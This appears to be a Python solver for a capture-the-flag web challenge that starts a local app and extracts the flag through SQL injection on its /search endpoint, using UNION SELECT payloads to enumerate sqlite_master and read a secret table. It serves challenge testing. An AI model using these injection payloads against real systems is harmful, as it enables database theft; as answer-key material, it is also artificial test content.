from __future__ import annotations

import os
import re
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import requests


def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def _http() -> requests.Session:
    s = requests.Session()
    s.trust_env = False
    return s


def _solve_url(base_url: str, design: dict[str, Any]) -> tuple[str, list[str]]:
    http = _http()

    def union(col: str, rest: str) -> str:
        return http.get(
            f"{base_url}/search",
            params={"q": f"zzz' UNION SELECT {col}, 'x' {rest} --"},
            timeout=5,
        ).text

    t_html = union("name", "FROM sqlite_master WHERE type='table'")
    m_tbl = re.search(r"(sec_[a-z]+_[0-9]+)", t_html)
    if not m_tbl:
        raise AssertionError("Could not enumerate secret table from sqlite_master")
    secret_tbl = m_tbl.group(1)
    secret_col = design["entities"]["secret_column"]

    f_html = union(secret_col, f"FROM {secret_tbl}")
    m_flag = re.search(r"CTF\{[0-9a-f]+\}", f_html)
    if not m_flag:
        raise AssertionError("Flag not found via UNION SELECT")
    return m_flag.group(0), [
        "visit /search",
        "enumerate sqlite_master via UNION SELECT",
        f"read {secret_tbl}.{secret_col}",
    ]


def solve(target: Any, design: dict[str, Any], test_flag: str = "CTF{0123456789abcdef01234567}") -> tuple[str, list[str]]:
    if isinstance(target, str) and target.startswith("http"):
        return _solve_url(target.rstrip("/"), design)

    app_dir = Path(target)
    port = _free_port()
    env = dict(os.environ, FLAG=test_flag, PORT=str(port), DB_PATH=str(app_dir / "runtime.db"))
    proc = subprocess.Popen(
        [sys.executable, str(app_dir / "app.py")],
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    base = f"http://127.0.0.1:{port}"
    http = _http()
    try:
        for _ in range(40):
            try:
                if http.get(f"{base}/healthz", timeout=0.5).status_code == 200:
                    break
            except Exception:
                time.sleep(0.1)
        return _solve_url(base, design)
    finally:
        proc.terminate()
        proc.wait(timeout=5)
